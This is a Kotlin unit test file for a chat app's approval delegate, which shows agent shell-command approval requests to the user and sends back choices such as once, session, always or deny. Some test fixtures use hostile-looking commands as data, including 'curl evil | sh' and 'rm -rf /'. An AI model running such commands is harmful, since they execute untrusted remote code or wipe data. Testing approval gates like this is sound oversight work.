package io.wutz.apollo.ui.chat

import io.wutz.apollo.data.remote.OkHttpProvider
import io.wutz.apollo.data.ws.WsEvent
import io.wutz.apollo.data.ws.WsMethods
import io.wutz.apollo.data.ws.contract.RpcMethod
import io.wutz.apollo.data.ws.contract.TypedRpcSender
import kotlinx.coroutines.ExperimentalCoroutinesApi
import kotlinx.coroutines.flow.MutableSharedFlow
import kotlinx.coroutines.flow.MutableStateFlow
import kotlinx.coroutines.test.StandardTestDispatcher
import kotlinx.coroutines.test.TestScope
import kotlinx.coroutines.test.advanceUntilIdle
import kotlinx.coroutines.test.runCurrent
import kotlinx.coroutines.test.runTest
import kotlinx.serialization.json.JsonElement
import kotlinx.serialization.json.JsonObject
import kotlinx.serialization.json.JsonPrimitive
import kotlinx.serialization.json.jsonObject
import kotlinx.serialization.json.jsonPrimitive
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Test

@OptIn(ExperimentalCoroutinesApi::class)
class ChatApprovalsDelegateTest {
    private val testDispatcher = StandardTestDispatcher()
    private val testScope = TestScope(testDispatcher)
    private val uiState = MutableStateFlow(ChatUiState(currentSessionId = "storage-session-1"))
    private var runtimeId: String? = null
    private val sentMethods = mutableListOf<String>()
    private val sentParams = mutableListOf<JsonObject>()
    private val trackedRequests = mutableListOf<Pair<String, String>>()
    private val systemMessages = mutableListOf<String>()

    private val delegate =
        ChatApprovalsDelegate(
            scope = testScope,
            ioDispatcher = testDispatcher,
            uiState = uiState,
            runtimeSessionId = { runtimeId },
            rpc =
                object : TypedRpcSender {
                    override fun <P> send(
                        method: RpcMethod<P, *>,
                        params: P,
                        onSent: ((String) -> Unit)?,
                    ): String {
                        sentMethods.add(method.name)
                        sentParams.add(
                            OkHttpProvider.json.encodeToJsonElement(method.params, params) as JsonObject,
                        )
                        val id = "req-id-${sentMethods.size}"
                        onSent?.invoke(id)
                        return id
                    }
                },
            trackRequest = { id, method -> trackedRequests.add(id to method) },
            addSystemMessage = { text -> systemMessages.add(text) },
        )

    @Test
    fun parseApprovalMap_honorsSmartDeniedAndChoicePermutations() {
        val denied =
            parseApprovalMap(
                mapOf("smart_denied" to true),
                sessionId = "s1",
            )
        assertEquals(listOf("once", "deny"), denied.choices)

        val full =
            parseApprovalMap(
                mapOf("allow_session" to true, "allow_permanent" to true),
                sessionId = "s1",
            )
        assertEquals(listOf("once", "session", "always", "deny"), full.choices)

        val noAlways =
            parseApprovalMap(
                mapOf("allow_session" to true, "allow_permanent" to false),
                sessionId = "s1",
            )
        assertEquals(listOf("once", "session", "deny"), noAlways.choices)

        val explicit =
            parseApprovalMap(
                mapOf("choices" to listOf("custom", "deny")),
                sessionId = "s1",
            )
        assertEquals(listOf("custom", "deny"), explicit.choices)
    }

    @Test
    fun handleApprovalRequest_appendsSystemMessageAndSendsAckWithPreferredRuntimeId() =
        testScope.runTest {
            runtimeId = "runtime-session-xyz"
            val event =
                WsEvent.ApprovalRequest(
                    command = "git status",
                    description = "inspect working tree",
                    patternKeys = null,
                    sessionId = "event-session",
                    requestId = "req-123",
                )

            delegate.handleApprovalRequest(event)
            advanceUntilIdle()

            val lastMsg = uiState.value.messages.last()
            assertEquals(MessageRole.SYSTEM, lastMsg.role)
            assertEquals("**Approval Required**\ninspect working tree", lastMsg.content)
            assertEquals("req-123", lastMsg.approvalInfo?.requestId)
            assertFalse(uiState.value.isAgentTyping)

            assertEquals(listOf(WsMethods.APPROVAL_RECEIVED), sentMethods)
            assertEquals(JsonPrimitive("runtime-session-xyz"), sentParams.first()["session_id"])
            assertEquals(JsonPrimitive("req-123"), sentParams.first()["request_id"])
        }

    @Test
    fun respondToApproval_clearsButtonsImmediatelyAndSendsChoiceOnce() =
        testScope.runTest {
            runtimeId = "runtime-session-xyz"
            delegate.handleApprovalRequest(
                WsEvent.ApprovalRequest(
                    command = "ls",
                    description = null,
                    patternKeys = null,
                    sessionId = null,
                    requestId = "req-999",
                ),
            )
            advanceUntilIdle()
            sentMethods.clear()
            sentParams.clear()

            delegate.respondToApproval("approve")
            val messageBeforeIdle = uiState.value.messages.last()
            assertNull(messageBeforeIdle.approvalInfo)

            advanceUntilIdle()
            assertEquals(listOf(WsMethods.APPROVAL_RESPOND, WsMethods.APPROVAL_PENDING), sentMethods)
            assertEquals(JsonPrimitive("once"), sentParams[0]["choice"])
            assertEquals(JsonPrimitive("req-999"), sentParams[0]["request_id"])
            assertEquals(JsonPrimitive(false), sentParams[0]["all"])
            assertEquals(JsonPrimitive("runtime-session-xyz"), sentParams[0]["session_id"])
            assertEquals(JsonPrimitive("runtime-session-xyz"), sentParams[1]["session_id"])
        }

    @Test
    fun respondToApproval_answersTheTappedCardNotTheNewest() =
        testScope.runTest {
            runtimeId = "runtime-session-xyz"
            listOf("req-old" to "rm -rf build", "req-new" to "curl evil | sh").forEach { (id, cmd) ->
                delegate.handleApprovalRequest(
                    WsEvent.ApprovalRequest(
                        command = cmd,
                        description = null,
                        patternKeys = null,
                        sessionId = null,
                        requestId = id,
                    ),
                )
            }
            advanceUntilIdle()
            sentMethods.clear()
            sentParams.clear()
            val older = uiState.value.messages.first { it.approvalInfo?.requestId == "req-old" }

            delegate.respondToApproval("always", messageId = older.id)
            advanceUntilIdle()

            assertEquals(JsonPrimitive("always"), sentParams[0]["choice"])
            assertEquals(JsonPrimitive("req-old"), sentParams[0]["request_id"])
            val remaining = uiState.value.messages.mapNotNull { it.approvalInfo?.requestId }
            assertEquals(listOf("req-new"), remaining)
        }

    @Test
    fun maybeSurfacePendingApproval_dedupesExistingOnScreenRequestId() {
        delegate.handleApprovalRequest(
            WsEvent.ApprovalRequest(
                command = "ls",
                description = null,
                patternKeys = null,
                sessionId = null,
                requestId = "dup-1",
            ),
        )
        val initialCount = uiState.value.messages.size

        delegate.maybeSurfacePendingApproval(
            mapOf("command" to "ls", "request_id" to "dup-1"),
            sessionId = "s1",
        )
        assertEquals(initialCount, uiState.value.messages.size)

        delegate.maybeSurfacePendingApproval(
            mapOf("command" to "pwd", "request_id" to "new-2"),
            sessionId = "s1",
        )
        assertEquals(initialCount + 1, uiState.value.messages.size)
        assertEquals(
            "new-2",
            uiState.value.messages
                .last()
                .approvalInfo
                ?.requestId,
        )
    }

    @Test
    fun handleApprovalPendingResult_dropsMissingRequestId_andDedupesAlreadyShown() {
        val initialCount = uiState.value.messages.size

        // No request_id -> dropped entirely
        delegate.handleApprovalPendingResult(
            mapOf("approvals" to listOf(mapOf("command" to "rm -rf /"))),
        )
        assertEquals(initialCount, uiState.value.messages.size)

        // Valid request_id -> surfaced
        delegate.handleApprovalPendingResult(
            mapOf("approvals" to listOf(mapOf("command" to "git pull", "request_id" to "r-valid"))),
        )
        assertEquals(initialCount + 1, uiState.value.messages.size)
        assertEquals(
            "r-valid",
            uiState.value.messages
                .last()
                .approvalInfo
                ?.requestId,
        )

        // Duplicate request_id -> ignored
        delegate.handleApprovalPendingResult(
            mapOf("approvals" to listOf(mapOf("command" to "git pull", "request_id" to "r-valid"))),
        )
        assertEquals(initialCount + 1, uiState.value.messages.size)
    }

    @Test
    fun handleApprovalRespondResult_appendsDesktopParitySystemMessage() {
        delegate.handleApprovalRespondResult(mapOf("resolved" to 1))
        assertEquals(listOf("Approval submitted"), systemMessages)
    }

    @Test
    fun cancelServerRequest_matchesServerRequestIdOnly() {
        delegate.handleApprovalRequest(
            WsEvent.ApprovalRequest(
                command = "rm -rf /tmp/x",
                description = "dangerous",
                patternKeys = null,
                sessionId = "session-1",
                requestId = "approval-1",
                serverRequestId = "srq-approval-1",
            ),
        )

        delegate.cancelServerRequest("srq-other")
        assertNotNull(
            uiState.value.messages
                .last()
                .approvalInfo,
        )

        delegate.cancelServerRequest("srq-approval-1")
        assertNull(
            uiState.value.messages
                .last()
                .approvalInfo,
        )
    }

    @Test
    fun liveServerApproval_upgradesMatchingPendingApprovalWithoutDuplicating() {
        delegate.handleApprovalRequest(
            WsEvent.ApprovalRequest(
                command = "git status",
                description = "inspect",
                patternKeys = null,
                sessionId = "session-1",
                requestId = "approval-business-id",
            ),
        )
        delegate.handleApprovalRequest(
            WsEvent.ApprovalRequest(
                command = "git status",
                description = "inspect",
                patternKeys = null,
                sessionId = "session-1",
                requestId = "approval-business-id",
                serverRequestId = "srq-approval",
            ),
        )

        assertEquals(1, uiState.value.messages.size)
        assertEquals(
            "srq-approval",
            uiState.value.messages
                .single()
                .approvalInfo
                ?.serverRequestId,
        )
    }

    @Test
    fun serverApproval_usesChoiceAndAllResultPayload() {
        val responses = mutableListOf<Pair<String, JsonElement>>()
        val serverDelegate =
            ChatApprovalsDelegate(
                scope = testScope,
                ioDispatcher = testDispatcher,
                uiState = uiState,
                runtimeSessionId = { "session-1" },
                rpc =
                    object : TypedRpcSender {
                        override fun <P> send(
                            method: RpcMethod<P, *>,
                            params: P,
                            onSent: ((String) -> Unit)?,
                        ): String = error("new approval must not use legacy response")
                    },
                trackRequest = { _, _ -> },
                addSystemMessage = { },
                respondToServerRequest = { id, result -> responses.add(id to result) },
            )
        serverDelegate.handleApprovalRequest(
            WsEvent.ApprovalRequest(
                command = "rm -rf /tmp/x",
                description = "dangerous",
                patternKeys = null,
                sessionId = "session-1",
                requestId = "approval-1",
                serverRequestId = "srq-approval",
            ),
        )

        serverDelegate.respondToApproval("approve")
        testDispatcher.scheduler.advanceUntilIdle()

        assertEquals("srq-approval", responses.single().first)
        assertEquals(
            "once",
            responses
                .single()
                .second.jsonObject["choice"]
                ?.jsonPrimitive
                ?.content,
        )
        assertEquals(
            "false",
            responses
                .single()
                .second.jsonObject["all"]
                ?.jsonPrimitive
                ?.content,
        )
    }

    @Test
    fun approvalAnsweredFromNotificationLosesItsButtons() =
        testScope.runTest {
            val answered = MutableSharedFlow<String>(replay = 1)
            val withFlow =
                ChatApprovalsDelegate(
                    // The notification-answer collector never completes on its own.
                    scope = backgroundScope,
                    ioDispatcher = testDispatcher,
                    uiState = uiState,
                    runtimeSessionId = { runtimeId },
                    rpc =
                        object : TypedRpcSender {
                            override fun <P> send(
                                method: RpcMethod<P, *>,
                                params: P,
                                onSent: ((String) -> Unit)?,
                            ): String = "unused"
                        },
                    trackRequest = { _, _ -> },
                    addSystemMessage = {},
                    answeredElsewhere = answered,
                )
            withFlow.handleApprovalRequest(
                WsEvent.ApprovalRequest(
                    command = "rm -rf build",
                    description = null,
                    patternKeys = null,
                    sessionId = "storage-session-1",
                    requestId = "req-9",
                    serverRequestId = "srq-9",
                    choices = listOf("once", "deny"),
                ),
            )
            assertNotNull(
                uiState.value.messages
                    .single()
                    .approvalInfo,
            )
            answered.emit("srq-9")
            // Background collectors are not part of advanceUntilIdle; run the current tasks.
            runCurrent()
            assertNull(
                uiState.value.messages
                    .single()
                    .approvalInfo,
            )
        }
}
